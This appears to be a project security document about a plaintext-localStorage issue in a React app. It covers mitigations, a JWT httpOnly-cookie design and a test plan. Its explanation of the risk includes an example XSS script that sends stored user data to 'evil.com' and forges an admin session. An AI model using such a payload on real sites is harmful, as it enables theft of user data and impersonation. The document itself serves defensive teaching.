# localStorage Security - Issue #7

## Summary
Fixed high-severity plaintext localStorage vulnerability by implementing session timeout, data sanitization, and activity tracking.

---

## Issue #7: Plaintext localStorage Storage (HIGH)

**Location:** `src/App.jsx:234-254`

**Problem:**
```javascript
const [currentUser, setCurrentUser] = useState(() => {
  const saved = localStorage.getItem('currentUser');
  return saved ? JSON.parse(saved) : null;
});

localStorage.setItem('currentUser', JSON.stringify(currentUser));
```

**Security Risks:**
1. **XSS Vulnerability** - localStorage accessible via JavaScript
2. **No Encryption** - Data stored in plaintext
3. **Persistent Storage** - Data survives browser close
4. **No Expiration** - Sessions never timeout
5. **No Sanitization** - Any field could be stored

### Why localStorage is Insecure

localStorage is vulnerable to XSS (Cross-Site Scripting) attacks:
```javascript
// Attacker can inject script via XSS
<script>
  // Steal user data
  const user = localStorage.getItem('currentUser');
  fetch('https://evil.com/steal?data=' + user);

  // Or impersonate user
  localStorage.setItem('currentUser', JSON.stringify({
    id: 'admin-001',
    username: 'admin'
  }));
</script>
```

---

## Fixes Implemented (Temporary Mitigations)

### 1. Session Timeout (30 Minutes)
```javascript
const SESSION_TIMEOUT = 30 * 60 * 1000; // 30 minutes
const timeSinceActivity = Date.now() - parseInt(lastActivity);

if (timeSinceActivity > SESSION_TIMEOUT) {
  // Auto-logout
  localStorage.removeItem('currentUser');
  localStorage.removeItem('lastActivity');
  return null;
}
```

**Benefits:**
- Limits exposure window
- Forces re-authentication
- Reduces risk of abandoned sessions

### 2. Activity Tracking
```javascript
const updateActivity = () => {
  if (currentUser) {
    localStorage.setItem('lastActivity', Date.now().toString());
  }
};

// Track: mousedown, keydown, scroll, touchstart
window.addEventListener('mousedown', updateActivity);
```

**Benefits:**
- Resets timeout on user activity
- Keeps active sessions alive
- Logs out inactive sessions

### 3. Data Sanitization
```javascript
// Sanitize user data - never store sensitive fields
const safeUserData = {
  id: currentUser.id,
  username: currentUser.username,
  displayName: currentUser.displayName,
  groupId: currentUser.groupId
  // Explicitly exclude: password, passwordHash, email, tokens
};
localStorage.setItem('currentUser', JSON.stringify(safeUserData));
```

**Benefits:**
- Whitelist approach - only safe fields stored
- Prevents accidental sensitive data storage
- Explicit about what's excluded

### 4. Clear on Logout
```javascript
if (currentUser) {
  localStorage.setItem('currentUser', JSON.stringify(safeUserData));
} else {
  localStorage.removeItem('currentUser');
  localStorage.removeItem('lastActivity');
}
```

**Benefits:**
- Cleans up session data
- No persistent data after logout
- Clear security boundary

### 5. Security Warning Comments
```javascript
// SECURITY NOTE: localStorage is vulnerable to XSS attacks.
// For production, use httpOnly cookies with JWT tokens.
// See LOCALSTORAGE_SECURITY.md for proper implementation.
```

**Benefits:**
- Alerts developers to security concern
- Points to documentation
- Prevents accidental production deployment

---

## Limitations of Current Implementation

### Still Vulnerable To:
1. **XSS Attacks** - If attacker injects script, they can:
   - Read localStorage (steal user info)
   - Modify localStorage (impersonate user)
   - Access private notes

2. **Browser Extensions** - Malicious extensions can access localStorage

3. **Shared Computers** - Data persists in browser

4. **Developer Tools** - Anyone with physical access can view/modify

### What This DOES NOT Protect Against:
- ❌ XSS attacks
- ❌ Malicious browser extensions
- ❌ Physical access to computer
- ❌ Browser developer tools

### What This DOES Protect Against:
- ✅ Abandoned session exposure (timeout)
- ✅ Accidental sensitive data storage (sanitization)
- ✅ Long-lived sessions (activity tracking)

---

## Proper Production Solution

### Use httpOnly Cookies with JWT Tokens

#### Server-Side (Express)
```javascript
import jwt from 'jsonwebtoken';
import cookieParser from 'cookie-parser';

app.use(cookieParser());

// Login endpoint
app.post('/api/login', async (req, res) => {
  const { username, password } = req.body;

  // Verify credentials (using bcrypt)
  const user = await verifyCredentials(username, password);
  if (!user) {
    return res.status(401).json({ error: 'Invalid credentials' });
  }

  // Create JWT token
  const token = jwt.sign(
    {
      id: user.id,
      username: user.username,
      groupId: user.groupId
    },
    process.env.JWT_SECRET,
    { expiresIn: '30m' } // 30 minute expiration
  );

  // Set httpOnly cookie
  res.cookie('authToken', token, {
    httpOnly: true,      // Cannot be accessed by JavaScript
    secure: true,        // HTTPS only
    sameSite: 'strict',  // CSRF protection
    maxAge: 30 * 60 * 1000  // 30 minutes
  });

  // Return safe user data (not token!)
  res.json({
    user: {
      id: user.id,
      username: user.username,
      displayName: user.displayName,
      groupId: user.groupId
    }
  });
});

// Authentication middleware
const authenticate = (req, res, next) => {
  const token = req.cookies.authToken;

  if (!token) {
    return res.status(401).json({ error: 'Not authenticated' });
  }

  try {
    const decoded = jwt.verify(token, process.env.JWT_SECRET);
    req.user = decoded;
    next();
  } catch (err) {
    return res.status(401).json({ error: 'Invalid token' });
  }
};

// Protected route example
app.get('/api/user/notes', authenticate, (req, res) => {
  // req.user contains decoded JWT data
  const notes = getNotes(req.user.id);
  res.json(notes);
});

// Logout endpoint
app.post('/api/logout', (req, res) => {
  res.clearCookie('authToken');
  res.json({ success: true });
});
```

#### Client-Side (React)
```javascript
// NO TOKEN STORAGE ON CLIENT!
const [currentUser, setCurrentUser] = useState(null);

// Login
const handleLogin = async (username, password) => {
  const response = await fetch('/api/login', {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    credentials: 'include',  // Send cookies
    body: JSON.stringify({ username, password })
  });

  if (response.ok) {
    const { user } = await response.json();
    setCurrentUser(user);  // Store in state, NOT localStorage
  }
};

// Protected API calls
const fetchNotes = async () => {
  const response = await fetch('/api/user/notes', {
    credentials: 'include'  // Send auth cookie automatically
  });

  if (response.status === 401) {
    // Token expired or invalid - logout
    setCurrentUser(null);
    return;
  }

  return await response.json();
};

// Logout
const handleLogout = async () => {
  await fetch('/api/logout', {
    method: 'POST',
    credentials: 'include'
  });
  setCurrentUser(null);
};
```

#### Environment Variables
```bash
# JWT secret (generate with: openssl rand -hex 32)
JWT_SECRET=your-random-secret-key-minimum-32-chars

# Cookie settings
COOKIE_SECURE=true  # HTTPS only in production
COOKIE_DOMAIN=yourdomain.com
```

---

## Security Comparison

| Feature | localStorage (Current) | httpOnly Cookies (Recommended) |
|---------|----------------------|--------------------------------|
| XSS Protection | ❌ Vulnerable | ✅ Protected |
| CSRF Protection | N/A | ✅ SameSite cookies |
| JavaScript Access | ❌ Yes (insecure) | ✅ No (secure) |
| Automatic Expiry | ✅ 30min | ✅ 30min |
| Token Refresh | ❌ No | ✅ Yes |
| Physical Access | ❌ Visible | ❌ Still visible |
| Browser Extensions | ❌ Can access | ✅ Cannot access |
| Developer Tools | ❌ Can view/modify | ⚠️ Can view only |

---

## Migration Path

### Phase 1 (Current): Mitigations
- ✅ Session timeout
- ✅ Data sanitization
- ✅ Activity tracking
- ✅ Security warnings

### Phase 2: JWT with Cookies
1. Install dependencies:
   ```bash
   npm install jsonwebtoken cookie-parser
   ```

2. Implement login endpoint with JWT

3. Add authentication middleware

4. Update client to use cookies

5. Remove localStorage usage

### Phase 3: Advanced Features
- Refresh tokens for long sessions
- Remember me functionality (longer expiry)
- Multi-device session management
- Force logout on password change
- Session revocation (blacklist)

---

## Additional Security Measures

### 1. Content Security Policy (CSP)
```javascript
// In server/index.js
app.use((req, res, next) => {
  res.setHeader(
    'Content-Security-Policy',
    "default-src 'self'; script-src 'self' 'unsafe-inline'; style-src 'self' 'unsafe-inline'"
  );
  next();
});
```

### 2. Input Sanitization
```javascript
import DOMPurify from 'dompurify';

// Sanitize user input before rendering
const safeNote = DOMPurify.sanitize(userNote);
```

### 3. Rate Limiting on Login
```javascript
import rateLimit from 'express-rate-limit';

const loginLimiter = rateLimit({
  windowMs: 15 * 60 * 1000, // 15 minutes
  max: 5, // 5 attempts
  message: 'Too many login attempts, please try again later'
});

app.post('/api/login', loginLimiter, async (req, res) => {
  // ...
});
```

### 4. HTTPS Only (Production)
```javascript
// Force HTTPS redirect
app.use((req, res, next) => {
  if (process.env.NODE_ENV === 'production' && !req.secure) {
    return res.redirect('https://' + req.headers.host + req.url);
  }
  next();
});
```

---

## Testing

### Test Session Timeout
1. Login to application
2. Wait 31 minutes without activity
3. Refresh page
4. Should be logged out automatically

### Test Activity Tracking
1. Login to application
2. Move mouse or click periodically
3. Wait 20 minutes with activity
4. Should still be logged in

### Test Data Sanitization
```javascript
// In browser console
const user = JSON.parse(localStorage.getItem('currentUser'));
console.log(user);
// Should only show: id, username, displayName, groupId
// Should NOT show: password, passwordHash, email, token
```

---

## Related Documentation

- Password security: `AUTH_AND_CORS_SECURITY.md`
- User management: `USERS_README.md`
- Original audit: `SECURITY_IMPROVEMENTS.md`

---

**Status:** ✅ Issue #7 mitigated (full fix requires JWT implementation)
**Date Fixed:** 2026-01-28
**Severity:** High → Mitigated (requires JWT for full fix)
**Current Protection:** Session timeout + data sanitization
**Recommended:** Implement JWT with httpOnly cookies for production
